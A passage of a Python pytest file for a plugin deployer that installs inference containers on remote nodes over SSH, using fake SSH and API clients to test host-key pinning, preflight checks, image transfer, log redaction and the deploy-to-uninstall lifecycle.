from __future__ import annotations

import base64
from contextlib import ExitStack
from datetime import UTC, datetime, timedelta
import hashlib
import http.server
import io
import json
import os
from pathlib import Path
import shlex
import shutil
import socket
import subprocess
import sys
import threading
import time
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock, patch
import uuid
import venv
from zipfile import ZipFile

from fastapi import FastAPI
from fastapi.testclient import TestClient
import httpx
import paramiko
import pytest

from yoao.contracts.inference.plugin import (
    PluginInstallation,
    PluginInstallationResponse,
    PluginManifest,
    PluginQuiesceResponse,
)

from app.api.v1 import admin_plugin_deployments as deployments_api
from app.api.v1 import admin_remote_nodes as remote_nodes_api
from app.db.enums import UserRole
from app.deps import get_current_user, get_db, require_plugin_deployer_auth
from app.services.identity_contracts import IdentityActorFacts
from app.services.plugin_deploy_operations import (
    DeployerConflict,
    DeployerValidationError,
    PluginDeployJobStore,
)
from app.services.remote_compute_nodes import (
    RemoteNodeError,
    build_restricted_authorized_keys_line,
    generate_node_ed25519_keypair,
    unwrap_node_private_key,
    wrap_node_private_key,
)

import importlib.util

OPS_DIR = Path(__file__).resolve().parents[3] / "scripts/ops"
if str(OPS_DIR) not in sys.path:
    sys.path.insert(0, str(OPS_DIR))

import plugin_ssh_deployer  # noqa: E402

_RUNNER_SPEC = importlib.util.spec_from_file_location(
    "plugin_deployer_runner_ssh_test", OPS_DIR / "plugin-deployer-runner.py"
)
assert _RUNNER_SPEC is not None and _RUNNER_SPEC.loader is not None
runner_mod = importlib.util.module_from_spec(_RUNNER_SPEC)
sys.modules["plugin_deployer_runner_ssh_test"] = runner_mod
_RUNNER_SPEC.loader.exec_module(runner_mod)


class _FakeChannel:
    def __init__(self, exit_code: int = 0) -> None:
        self._exit_code = exit_code
        self.write_shutdown = False

    def recv_exit_status(self) -> int:
        return self._exit_code

    def shutdown_write(self) -> None:
        self.write_shutdown = True


class _FakeStream:
    def __init__(
        self,
        data: bytes = b"",
        exit_code: int = 0,
        sink: bytearray | None = None,
    ) -> None:
        self._buf = io.BytesIO(data)
        self.channel = _FakeChannel(exit_code)
        self.written = sink if sink is not None else bytearray()
        self.closed = False

    def read(self) -> bytes:
        return self._buf.read()

    def write(self, chunk: bytes) -> None:
        self.written.extend(chunk)

    def flush(self) -> None:
        return None

    def close(self) -> None:
        self.closed = True


class _FakeSftpFile:
    def __init__(self, store: dict[str, bytes], path: str) -> None:
        self._store = store
        self._path = path
        self._buf = bytearray()

    def write(self, data: bytes | str) -> None:
        raw = data.encode("utf-8") if isinstance(data, str) else data
        self._buf.extend(raw)

    def __enter__(self) -> _FakeSftpFile:
        return self

    def __exit__(self, exc_type, exc, tb) -> None:
        if exc_type is None:
            self._store[self._path] = bytes(self._buf)


class _FakeSftp:
    def __init__(self, files: dict[str, bytes], modes: dict[str, int]) -> None:
        self._files = files
        self._modes = modes
        self.closed = False

    def open(self, path: str, mode: str = "wb") -> _FakeSftpFile:
        return _FakeSftpFile(self._files, path)

    def chmod(self, path: str, mode: int) -> None:
        self._modes[path] = mode

    def close(self) -> None:
        self.closed = True


class _FakeSshClient:
    def __init__(self, handler) -> None:
        self._handler = handler
        self.commands: list[str] = []
        self.stdin_payloads: list[bytes] = []
        self.sftp_files: dict[str, bytes] = {}
        self.sftp_modes: dict[str, int] = {}
        self.closed = False

    def open_sftp(self) -> _FakeSftp:
        return _FakeSftp(self.sftp_files, self.sftp_modes)

    def exec_command(self, cmd: str, timeout: float = 60.0):
        self.commands.append(cmd)
        sink = bytearray()
        self.stdin_payloads.append(sink)
        rc, out, err = self._handler(cmd, self)
        stdin = _FakeStream(exit_code=rc, sink=sink)
        stdout = _FakeStream(out.encode("utf-8"), exit_code=rc)
        stderr = _FakeStream(err.encode("utf-8"), exit_code=rc)
        return stdin, stdout, stderr

    def close(self) -> None:
        self.closed = True


def _sample_oci_manifest_dict(
    *,
    device: str = "cpu",
    entrypoint: list[str] | None = None,
) -> dict[str, object]:
    return {
        "manifest_schema": "yoao-extension-manifest/v1",
        "extension_point": "inference",
        "plugin_id": "yoao.ocr.rapidocr",
        "version": "1.2.0",
        "display_name": "RapidOCR Remote",
        "description": "Remote managed OCR",
        "publisher": "YOAO Official",
        "license": "Apache-2.0",
        "protocol_version": "yoao-inference/v2",
        "entrypoint": entrypoint or ["python3", "-m", "rapidocr_plugin"],
        "capabilities": ["inference", "ocr"],
        "resource": {"memory_mb": 1024},
        "extension": {
            "execution_mode": "container",
            "compute": {
                "device": device,
                "gpu_memory_mb": 2048 if device == "cuda" else 0,
            },
            "models": [
                {
                    "id": "rapidocr-ppv4",
                    "task": "ocr",
                    "is_interactive": False,
                    "supported_prompts": ["none"],
                    "supported_inputs": ["full_image"],
                    "supported_geometric_outputs": ["bbox"],
                }
            ],
            "pools": {"ocr": {"cap": 2}},
            "asset_manifest_sha256": "1" * 64,
            "allowed_asset_sources": [],
            "managed_model_compatibility": [],
        },
    }


def _sample_manifest_dict(
    *,
    execution_mode: str = "container",
    device: str = "cpu",
    artifact: str | None = None,
    embed_artifact: bool = True,
    lockfile_sha256: str | None = None,
    entrypoint: list[str] | None = None,
) -> dict[str, object]:
    doc: dict[str, object] = {
        "plugin_id": "yoao.ocr.rapidocr",
        "version": "1.2.0",
        "display_name": "RapidOCR Remote",
        "description": "Remote managed OCR",
        "publisher": "YOAO Official",
        "license": "Apache-2.0",
        "protocol_version": "yoao-inference/v2",
        "execution_mode": execution_mode,
        "entrypoint": entrypoint or ["python3", "-m", "rapidocr_plugin"],
        "capabilities": ["inference", "ocr"],
        "models": [
            {
                "id": "rapidocr-ppv4",
                "task": "ocr",
                "is_interactive": False,
                "supported_prompts": ["none"],
                "supported_inputs": ["full_image"],
                "supported_geometric_outputs": ["bbox"],
            }
        ],
        "pools": {"ocr": {"cap": 2}},
        "resource": {
            "device": device,
            "memory_mb": 1024,
            "gpu_memory_mb": 2048 if device == "cuda" else 0,
        },
        "asset_manifest_sha256": "1" * 64 if execution_mode == "container" else None,
        "allowed_asset_sources": [],
        "managed_model_compatibility": [],
    }
    if execution_mode == "container":
        if embed_artifact:
            doc["artifact"] = artifact
    else:
        doc["artifact"] = None
        doc["lockfile_sha256"] = lockfile_sha256
    return doc


class _FakePluginsApi:
    def __init__(self) -> None:
        self.calls: list[tuple[str, object]] = []
        self.records: dict[str, PluginInstallationResponse] = {}
        self.stopped_containers: dict[str, set[str]] = {}
        self.stopped_generations: dict[str, int] = {}
        self.active_launch: dict[str, dict[str, object]] = {}

    def _build_response(
        self,
        *,
        installation_id: uuid.UUID,
        registry_id: uuid.UUID,
        status: str,
        revision: int,
        manifest: PluginManifest,
        resource,
        source_tier: str,
    ) -> PluginInstallationResponse:
        rec = PluginInstallation(
            installation_id=installation_id,
            execution_mode=manifest.execution_mode,
            source_tier=source_tier,
            status=status,
            revision=revision,
            manifest=manifest,
            resource=resource,
        )
        return PluginInstallationResponse(
            registry_id=registry_id,
            installation=rec,
        )

    def prepare(self, req) -> PluginInstallationResponse:
        inst_id = req.installation_id or uuid.uuid4()
        reg_id = uuid.uuid5(inst_id, "registry")
        resp = self._build_response(
            installation_id=inst_id,
            registry_id=reg_id,
            status="prepared",
            revision=1,
            manifest=req.manifest,
            resource=req.resource,
            source_tier=getattr(req, "source_tier", "official"),
        )
        key = str(inst_id)
        self.records[key] = resp
        self.stopped_containers.setdefault(key, set())
        self.calls.append(("prepare", key))
        return resp

    def get(self, installation_id: str) -> PluginInstallationResponse:
        return self.records[str(installation_id)]

    def activate(self, installation_id: str, req) -> PluginInstallationResponse:
        key = str(installation_id)
        cur = self.records[key]
        assert req.expected_revision == cur.installation.revision
        if cur.installation.execution_mode == "container":
            assert req.receipt is not None
            cid = req.receipt.container_id
            if cid in self.stopped_containers.get(key, set()):
                raise RuntimeError("stopped container_id cannot be reactivated")
            self.active_launch[key] = req.receipt.model_dump(mode="json")
        else:
            assert req.process_receipt is not None
            prev_stopped_gen = self.stopped_generations.get(key, 0)
            if req.process_receipt.launch_generation <= prev_stopped_gen:
                raise RuntimeError(
                    "launch_generation must advance past stopped generation"
                )
            self.active_launch[key] = req.process_receipt.model_dump(mode="json")
        nxt = self._build_response(
            installation_id=cur.installation.installation_id,
            registry_id=cur.registry_id,
            status="active",
            revision=cur.installation.revision + 1,
            manifest=cur.installation.manifest,
            resource=cur.installation.resource,
            source_tier=cur.installation.source_tier,
        )
        self.records[key] = nxt
        self.calls.append(("activate", key))
        return nxt

    def disable(
        self, installation_id: str, expected_revision: int
    ) -> PluginInstallationResponse:
        key = str(installation_id)
        cur = self.records[key]
        assert expected_revision == cur.installation.revision
        nxt = self._build_response(
            installation_id=cur.installation.installation_id,
            registry_id=cur.registry_id,
            status="disabled",
            revision=cur.installation.revision + 1,
            manifest=cur.installation.manifest,
            resource=cur.installation.resource,
            source_tier=cur.installation.source_tier,
        )
        self.records[key] = nxt
        self.calls.append(("disable", key))
        return nxt

    def quiesce(
        self, installation_id: str, expected_revision: int
    ) -> PluginQuiesceResponse:
        key = str(installation_id)
        cur = self.records[key]
        assert expected_revision == cur.installation.revision
        launch = self.active_launch.get(key) or {}
        if cur.installation.execution_mode == "container" and launch.get(
            "container_id"
        ):
            self.stopped_containers.setdefault(key, set()).add(
                str(launch["container_id"])
            )
        elif cur.installation.execution_mode == "uv_venv" and launch.get(
            "launch_generation"
        ):
            self.stopped_generations[key] = int(launch["launch_generation"])
        nxt = self._build_response(
            installation_id=cur.installation.installation_id,
            registry_id=cur.registry_id,
            status=cur.installation.status,
            revision=cur.installation.revision + 1,
            manifest=cur.installation.manifest,
            resource=cur.installation.resource,
            source_tier=cur.installation.source_tier,
        )
        self.records[key] = nxt
        self.calls.append(("quiesce", key))
        return PluginQuiesceResponse(
            **nxt.model_dump(),
            safe_to_stop=True,
            launch=None,
            process_launch=None,
        )

    def retire(
        self, installation_id: str, expected_revision: int
    ) -> PluginInstallationResponse:
        key = str(installation_id)
        cur = self.records[key]
        assert expected_revision == cur.installation.revision
        nxt = self._build_response(
            installation_id=cur.installation.installation_id,
            registry_id=cur.registry_id,
            status="retired",
            revision=cur.installation.revision + 1,
            manifest=cur.installation.manifest,
            resource=cur.installation.resource,
            source_tier=cur.installation.source_tier,
        )
        self.records[key] = nxt
        self.calls.append(("retire", key))
        return nxt

    def cancel_prepared(
        self, installation_id: str, expected_revision: int
    ) -> PluginInstallationResponse:
        key = str(installation_id)
        cur = self.records[key]
        assert expected_revision == cur.installation.revision
        nxt = self._build_response(
            installation_id=cur.installation.installation_id,
            registry_id=cur.registry_id,
            status="retired",
            revision=cur.installation.revision + 1,
            manifest=cur.installation.manifest,
            resource=cur.installation.resource,
            source_tier=cur.installation.source_tier,
        )
        self.records[key] = nxt
        self.calls.append(("cancel_prepared", key))
        return nxt


def _make_rsa_key() -> tuple[paramiko.PKey, str]:
    key = paramiko.RSAKey.generate(2048)
    digest = hashlib.sha256(key.asbytes()).digest()
    fp = f"SHA256:{base64.b64encode(digest).decode('ascii').rstrip('=')}"
    return key, fp


def test_paired_node_keypair_wrap_unwrap_and_revocation_guard() -> None:
    node_id = uuid.uuid4()
    pub, priv, key_fp, comment = generate_node_ed25519_keypair(node_id, 1)
    assert pub.startswith("ssh-ed25519 ")
    assert "BEGIN OPENSSH PRIVATE KEY" in priv
    assert key_fp.startswith("SHA256:")
    assert comment == f"yoao-node:{node_id}:g1"

    restricted = build_restricted_authorized_keys_line(pub, comment)
    assert restricted.startswith(
        'restrict,port-forwarding,permitlisten="127.0.0.1:*" ssh-ed25519 '
    )
    assert comment in restricted

    wrapped = wrap_node_private_key(priv)
    assert wrapped != priv
    assert "BEGIN OPENSSH PRIVATE KEY" not in wrapped
    assert unwrap_node_private_key(wrapped) == priv

    with pytest.raises(RemoteNodeError) as revoked_exc:
        unwrap_node_private_key("")
    assert revoked_exc.value.code == "remote_node_key_revoked"
    assert revoked_exc.value.status_code == 409

    with pytest.raises(RemoteNodeError) as tampered_exc:
        unwrap_node_private_key(wrapped[:-4] + "AAAA")
    assert tampered_exc.value.code == "remote_node_key_decrypt_failed"


def test_strict_host_key_policy_rejects_changed_fingerprint() -> None:
    key1, fp1 = _make_rsa_key()
    key2, _fp2 = _make_rsa_key()
    policy = plugin_ssh_deployer.StrictPinnedHostKeyPolicy(fp1)
    dummy_client = MagicMock()
    policy.missing_host_key(dummy_client, "192.168.1.50", key1)
    with pytest.raises(plugin_ssh_deployer.SshHostKeyMismatchError):
        policy.missing_host_key(dummy_client, "192.168.1.50", key2)


def test_uv_preflight_compares_driver_and_toolkit_independently(tmp_path, monkeypatch):
    for name, line in (
        ("nvidia-smi", "Driver Version: 570.86  CUDA Version: 12.8"),
        ("nvcc", "Cuda compilation tools, release 12.1, V12.1.105"),
        ("ninja", "1.13.0"),
    ):
        tool = tmp_path / name
        tool.write_text(f"#!/bin/sh\necho '{line}'\n")
        tool.chmod(0o755)
    monkeypatch.setenv("PATH", str(tmp_path))
    assert plugin_ssh_deployer.missing_uv_system_dependencies(
        [
            "cuda-driver>=12.8",
            "cuda-toolkit>=12.1",
            "cuda-toolkit>=12.2",
            "cuda-driver>=12.10",
            "ninja-build",
        ]
    ) == ["cuda-toolkit>=12.2", "cuda-driver>=12.10"]


def test_remote_preflight_blocks_arch_mismatch_disk_port_and_missing_gpu_runtime() -> (
    None
):
    arm_facts = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="aarch64",
        docker_available=True,
        nvidia_container_runtime_available=False,
        uv_available=True,
        free_disk_mb=50000,
        gpus=[],
        nvidia_driver_version=None,
        port_in_use=False,
    )
    with pytest.raises(plugin_ssh_deployer.SshPreflightError, match="CPU 架构不匹配"):
        plugin_ssh_deployer.validate_remote_host_preflight(
            arm_facts,
            runtime_mode="container",
            target_port=8005,
            expected_arch="amd64",
        )

    low_disk = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        uv_available=False,
        free_disk_mb=512,
        gpus=[],
        port_in_use=False,
    )
    with pytest.raises(plugin_ssh_deployer.SshPreflightError, match="可用磁盘空间不足"):
        plugin_ssh_deployer.validate_remote_host_preflight(
            low_disk,
            runtime_mode="container",
            target_port=8005,
            required_disk_mb=2048,
        )

    port_busy = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        uv_available=False,
        free_disk_mb=20000,
        gpus=[],
        port_in_use=True,
    )
    with pytest.raises(plugin_ssh_deployer.SshPreflightError, match="已被其他服务占用"):
        plugin_ssh_deployer.validate_remote_host_preflight(
            port_busy,
            runtime_mode="container",
            target_port=8005,
        )

    no_nvidia_rt = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        nvidia_container_runtime_available=False,
        uv_available=False,
        free_disk_mb=20000,
        gpus=[
            {
                "physical_gpu_uuid": "GPU-11111111-2222-3333-4444-555555555555",
                "name": "RTX 4090",
                "memory_mb": 24576,
                "driver_version": "550.54.14",
            }
        ],
        nvidia_driver_version="550.54.14",
        port_in_use=False,
    )
    with pytest.raises(plugin_ssh_deployer.SshPreflightError, match="NVIDIA Container"):
        plugin_ssh_deployer.validate_remote_host_preflight(
            no_nvidia_rt,
            runtime_mode="container",
            target_port=8005,
            require_gpu=True,
            requested_gpu_uuid="GPU-11111111-2222-3333-4444-555555555555",
        )


def test_ensure_remote_image_reuses_pulls_and_pushes_with_digest_and_byte_accounting() -> (
    None
):
    digest = f"sha256:{'a' * 64}"
    image_ref = f"ghcr.io/yoao-labs/rapidocr-cpu@{digest}"
    img_id = f"sha256:{'1' * 64}"

    reuse_client = _FakeSshClient(
        lambda cmd, _c: (
            (0, f"{img_id}|amd64|linux|{json.dumps([image_ref])}\n", "")
            if "docker image inspect" in cmd
            else (1, "", "unexpected")
        )
    )
    reuse_facts = plugin_ssh_deployer.RemoteHostFacts(
        arch="x86_64",
        docker_available=True,
        uv_available=False,
        free_disk_mb=50000,
        gpus=[],
        port_in_use=False,
        remote_has_image=True,
        remote_image_id=img_id,
        remote_image_arch="amd64",
        remote_image_digests=[image_ref],
        remote_can_pull=True,
    )
    reuse_report = plugin_ssh_deployer.ensure_remote_image(
        reuse_client, image_ref=image_ref, facts=reuse_facts
    )
    assert reuse_report.strategy == "reused_existing"
    assert reuse_report.ssh_bytes_transferred == 0
    assert reuse_report.verified_image_id == img_id
    assert not any(
        "docker pull" in c or "docker load" in c for c in reuse_client.commands
    )

    pull_client = _FakeSshClient(
        lambda cmd, _c: (
            (0, f"{img_id}|amd64|linux|{json.dumps([image_ref])}\n", "")
            if "docker image inspect" in cmd
            else (0, "pulled\n", "")
        )
    )
    pull_facts = plugin_ssh_deployer.RemoteHostFacts(
        arch="x86_64",
        docker_available=True,
        uv_available=False,
        free_disk_mb=50000,
        gpus=[],
        port_in_use=False,
        remote_has_image=False,
        remote_can_pull=True,
    )
    pull_report = plugin_ssh_deployer.ensure_remote_image(
        pull_client, image_ref=image_ref, facts=pull_facts
    )
    assert pull_report.strategy == "remote_pull"
    assert pull_report.ssh_bytes_transferred == 0
    assert any("docker pull" in c for c in pull_client.commands)
    assert not any("docker load" in c for c in pull_client.commands)

    push_client = _FakeSshClient(
        lambda cmd, _c: (
            (0, f"{img_id}|amd64|linux|[]\n", "")
            if "docker image inspect" in cmd
            else (0, f"Loaded image ID: {img_id}\n", "")
        )
    )
    push_facts = plugin_ssh_deployer.RemoteHostFacts(
        arch="x86_64",
        docker_available=True,
        uv_available=False,
        free_disk_mb=50000,
        gpus=[],
        port_in_use=False,
        remote_has_image=False,
        remote_can_pull=False,
    )
    push_report = plugin_ssh_deployer.ensure_remote_image(
        push_client,
        image_ref=image_ref,
        facts=push_facts,
        expected_arch="amd64",
        expected_image_id=img_id,
        local_image_streamer=lambda _ref: [b"chunk1-", b"chunk2-data"],
    )
    assert push_report.strategy == "ssh_push"
    assert push_report.ssh_bytes_transferred == len(b"chunk1-chunk2-data")
    assert push_report.verified_image_id == img_id

    def _broken_stream(_ref: str):
        yield b"partial"
        raise OSError("broken pipe")

    with pytest.raises(plugin_ssh_deployer.SshTransferInterruptedError):
        plugin_ssh_deployer.ensure_remote_image(
            push_client,
            image_ref=image_ref,
            facts=push_facts,
            local_image_streamer=_broken_stream,
        )


def test_runner_ssh_container_deploy_registers_real_installation_disconnects_and_supports_reauth_lifecycle(
    tmp_path: Path,
) -> None:
    store = PluginDeployJobStore(tmp_path / "queue")
    plugins_api = _FakePluginsApi()
    fp = f"SHA256:{'B' * 43}"
    image_ref = f"ghcr.io/yoao-labs/rapidocr-cpu@sha256:{'c' * 64}"
    img_id = f"sha256:{'2' * 64}"
    cid_gen1 = "a" * 64
    cid_gen2 = "b" * 64
    manifest_json = json.dumps(_sample_oci_manifest_dict())

    remote_state: dict[str, object] = {
        "container_id": None,
        "running": False,
        "next_cids": [cid_gen1, cid_gen2],
        "fail_remove": False,
        "foreign_replace_cid": None,
    }
    opened_clients: list[_FakeSshClient] = []

    def _ssh_handler(cmd: str, client: _FakeSshClient) -> tuple[int, str, str]:
        if cmd == "uname -sm":
            return 0, "Linux x86_64\n", ""
        if cmd.startswith("cat /proc/sys/kernel/random/boot_id"):
            return 0, "boot-node-1\n", ""
        if "docker info --format" in cmd:
            return 0, "27.1.1|{}|runc\n", ""
        if "command -v uv" in cmd:
            return 0, "/usr/local/bin/uv\n", ""
        if "df -Pm ." in cmd:
            return 0, "64000\n", ""
        if "nvidia-smi" in cmd:
            return 1, "", ""
        if "in_use=(c.connect_ex" in cmd:
            return (0 if remote_state["running"] else 1), "", ""
        if "docker image inspect --format" in cmd:
            return 0, f"{img_id}|amd64|linux|{json.dumps([image_ref])}\n", ""
        if cmd.startswith("docker image inspect "):
            payload = [
                {
                    "Id": img_id,
                    "Architecture": "amd64",
                    "Config": {"Labels": {"io.yoao.plugin.manifest": manifest_json}},
                }
            ]
            return 0, json.dumps(payload) + "\n", ""
        if "docker inspect --format '{{.Id}}'" in cmd:
            if remote_state["container_id"]:
                return 0, str(remote_state["container_id"]) + "\n", ""
            return 1, "", "No such container"
        if (
            "docker inspect --format '{{.Id}}|{{.Image}}|{{.State.Running}}|{{.State.StartedAt}}'"
            in cmd
        ):
            active_cid = remote_state["container_id"]
            if not active_cid:
                return 1, "", "No such container"
            return 0, f"{active_cid}|{img_id}|true|2026-12-18T00:00:00Z\n", ""
        if "docker inspect --format" in cmd and "io.yoao.plugin.installation" in cmd:
            active_cid = (
                remote_state["foreign_replace_cid"] or remote_state["container_id"]
            )
            if not active_cid:
                return 1, "", "No such container"
            inst_lbl = str(remote_state.get("inst_id") or "")
            job_lbl = str(remote_state.get("job_id") or "")
            reg_lbl = str(remote_state.get("reg_id") or "")
            if "io.yoao.plugin.deploy_job" in cmd:
                return (
                    0,
                    f"{active_cid}|{img_id}|true|{job_lbl}|{inst_lbl}|{reg_lbl}\n",
                    "",
                )
            return 0, f"{active_cid}|{img_id}|true|{inst_lbl}\n", ""
        if "mkdir -p -m 0700" in cmd and "realpath" in cmd:
            return 0, "/home/ubuntu/.local/share/yoao/plugins/instances/inst\n", ""
        if "docker run -d" in cmd:
            assert "YOAO_PLUGIN_AUTH_TOKEN=" not in cmd
            cids = list(remote_state["next_cids"])  # type: ignore[arg-type]
            chosen = cids.pop(0)
            remote_state["next_cids"] = cids
            remote_state["container_id"] = chosen
            remote_state["running"] = True
            for part in cmd.split():
                if part.startswith("io.yoao.plugin.installation="):
                    remote_state["inst_id"] = part.split("=", 1)[1]
                elif part.startswith("io.yoao.plugin.deploy_job="):
                    remote_state["job_id"] = part.split("=", 1)[1]
                elif part.startswith("io.yoao.plugin.registry="):
                    remote_state["reg_id"] = part.split("=", 1)[1]
            return 0, f"{chosen}\n", ""
        if "connect_ex" in cmd:
            return 0, "", ""
        if "docker logs --tail" in cmd:
            tok = str(remote_state.get("observed_token") or "")
            return (
                0,
                f"Authorization: Bearer {tok}\npassword=OneTimePw123!\nready on 8005\n",
                "",
            )
        if "docker rm -f" in cmd:
            if remote_state["fail_remove"]:
                return 1, "", "device or resource busy"
            remote_state["container_id"] = None
            remote_state["running"] = False
            return 0, "removed\n", ""
        if cmd.startswith("rm -rf "):
            return 0, "", ""
        return 0, "", ""

    remote_node_id = str(uuid.uuid4())
    paired_priv_key = "-----BEGIN OPENSSH PRIVATE KEY-----\npaired-container-key\n-----END OPENSSH PRIVATE KEY-----\n"

    def _open_client(**kwargs):
        assert kwargs["expected_fingerprint"] == fp
        assert kwargs["auth_method"] == "private_key"
        assert kwargs["private_key"] == paired_priv_key
        c = _FakeSshClient(_ssh_handler)
        opened_clients.append(c)
        return c

    probed_tokens: list[str] = []

    def _probe_remote(host: str, port: int, token: str | None):
        assert opened_clients and opened_clients[-1].closed is True
        assert host == "192.168.10.50" and port == 8005
        assert token and len(token) == 64
        probed_tokens.append(token)
        remote_state["observed_token"] = token
        return {"ready": True, "compute": {"effective_device": "cpu"}}, {}

    runner = runner_mod.PluginDeployerRunner(
        deployment="local",
        api_url="http://192.168.10.1:8000",
        state_root=tmp_path / "runner-state",
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18100],
        store=store,
        api_client=SimpleNamespace(plugins=plugins_api),
        api_token="runner-secret-api-token",
        runtime=MagicMock(),
        retirement_checker=lambda _id: None,
        ssh_credential_consumer=lambda nid, **kw: {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": paired_priv_key,
        },
        ssh_client_factory=_open_client,
        remote_endpoint_prober=_probe_remote,
    )
    runner.write_heartbeat()

    deploy_job = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "catalog_id": "rapidocr",
            "name": "remote-ocr-ssh",
            "remote_node_id": remote_node_id,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "image": image_ref,
            "host_port": 8005,
            "source_tier": "official",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(deploy_job["id"])
    finished = runner.poll_once()
    assert finished is not None and finished["status"] == "succeeded", finished
    res = finished["result"]
    inst_id = str(uuid.UUID(res["installation_id"]))
    assert not inst_id.startswith("ssh-")
    assert res["ssh_disconnected"] is True
    assert res["adopted_existing"] is False
    assert res["transfer_strategy"] == "reused_existing"
    assert res["ssh_bytes_transferred"] == 0
    assert res["container_id"] == cid_gen1
    assert res["needs_asset_approval"] is True
    assert res["auto_approved_assets"] is False
    assert res["trial_ready"] is False
    assert res["reachability"]["trial_ready"] is True
    assert res["failed_direction"] is None
    assert opened_clients[-1].closed is True
    assert plugins_api.calls == [("prepare", inst_id), ("activate", inst_id)]
    for sftp_content in opened_clients[-1].sftp_files.values():
        assert b"paired-container-key" not in sftp_content

    hb = store.heartbeat("local")
    assert hb is not None
    assert inst_id in hb["owned_installations"]
    assert len(hb["ssh_targets"]) == 1
    assert hb["ssh_targets"][0]["installation_id"] == inst_id
    assert hb["ssh_targets"][0]["remote_node_id"] == remote_node_id
    assert "paired-container-key" not in json.dumps(hb)

    local_stop_job = store.reserve(
        action="stop_inference_container",
        payload={"installation_id": inst_id, "expected_revision": 2},
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(local_stop_job["id"])
    rejected_local = runner.poll_once()
    assert rejected_local is not None and rejected_local["status"] == "failed"
    assert "SSH 重新授权" in (rejected_local["error"] or "")
    assert rejected_local["requires_inspection"] is False

    logs_job = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": remote_node_id,
            "expected_revision": 2,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "logs",
            "tail": 50,
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(logs_job["id"])
    done_logs = runner.poll_once()
    assert done_logs is not None and done_logs["status"] == "succeeded"
    joined_logs = "\n".join(done_logs["result"]["lines"])
    assert "OneTimePw123!" not in joined_logs
    assert probed_tokens[0] not in joined_logs
    assert "[REDACTED]" in joined_logs
    assert opened_clients[-1].closed is True

    restart_job = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": remote_node_id,
            "expected_revision": 2,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "restart",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(restart_job["id"])
    done_restart = runner.poll_once()
    assert done_restart is not None and done_restart["status"] == "succeeded", (
        done_restart
    )
    assert done_restart["result"]["container_id"] == cid_gen2
    assert done_restart["result"]["status"] == "active"
    assert done_restart["result"]["revision"] == 5

    remote_state["foreign_replace_cid"] = "f" * 64
    tampered_job = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": remote_node_id,
            "expected_revision": 5,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "uninstall",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(tampered_job["id"])
    tampered_res = runner.poll_once()
    assert tampered_res is not None and tampered_res["status"] == "failed"
    assert "身份已被替换" in (tampered_res["error"] or "")
    assert tampered_res["requires_inspection"] is False
    assert plugins_api.get(inst_id).installation.status == "active"
    remote_state["foreign_replace_cid"] = None

    remote_state["fail_remove"] = True
    stuck_job = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": remote_node_id,
            "expected_revision": 5,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "uninstall",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(stuck_job["id"])
    stuck_res = runner.poll_once()
    assert stuck_res is not None and stuck_res["status"] == "failed"
    assert stuck_res["requires_inspection"] is True
    assert plugins_api.get(inst_id).installation.status == "disabled"

    remote_state["fail_remove"] = False
    store.acknowledge(stuck_job["id"])
    cur_rev = plugins_api.get(inst_id).installation.revision
    uninstall_job = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": remote_node_id,
            "expected_revision": cur_rev,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "uninstall",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(uninstall_job["id"])
    done_uninstall = runner.poll_once()
    assert done_uninstall is not None and done_uninstall["status"] == "succeeded"
    assert done_uninstall["result"]["status"] == "retired"
    assert plugins_api.get(inst_id).installation.status == "retired"
    assert not (runner.state_root / "ssh-targets" / f"{inst_id}.json").exists()


def _ssh_uv_project(root: Path, *, device: str = "cpu", planned: bool = False) -> Path:
    source = root / "rapidocr"
    source.mkdir(parents=True)
    (source / "serve.py").write_text(
        "import os, signal, device_backend\nfrom pathlib import Path\n"
